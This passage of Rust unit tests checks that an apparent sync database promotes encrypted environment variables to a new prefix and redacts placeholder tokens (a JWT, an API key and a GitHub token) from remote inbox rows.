            crate::db::schema::localdb::encrypt_legacy_env_vars(&c);
            let promoted: String = c
                .query_row(
                    "SELECT extra_env FROM account_cli WHERE user_id = 'uid_r2' AND cli = 'droid'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert!(
                promoted.starts_with(crate::crypto::ENV_VAR_PREFIX),
                "account_cli.extra_env must promote from enc:local:v1: to enc:v1: on login"
            );
        }
    }

    #[test]
    fn test_round2_p2_02_apply_remote_row_redacts_remote_inbox_pulls() {
        let conn = setup_test_db();
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (1, 'WS', '/tmp/ws_inbox')",
            [],
        )
        .unwrap();
        let row = MirrorRow {
            sid: "inbox_remote_1".into(),
            hlc: "100".into(),
            device_id: "remote-dev".into(),
            deleted: false,
            data: serde_json::json!({
                "workspace_id": 1,
                "title": "Result Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.sig",
                "output": "key=sk-ant-api03-ABCDEF1234567890ABCDEF1234567890",
                "status": "unread",
                "payload": "ghp_ABCDEF1234567890ABCDEF1234567890ABCD"
            })
            .as_object()
            .unwrap()
            .clone(),
        };
        apply_remote_row(&conn, "inbox", &row, "local-dev").unwrap();
        let (title, output, payload): (String, String, Option<String>) = conn
            .query_row(
                "SELECT title, output, payload FROM inbox ORDER BY id DESC LIMIT 1",
                [],
                |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
            )
            .unwrap();
        assert!(!title.contains("eyJhbGciOi"));
        assert!(!output.contains("sk-ant-api03-ABCDEF"));
        assert!(!payload.unwrap_or_default().contains("ghp_ABCDEF"));
    }
}

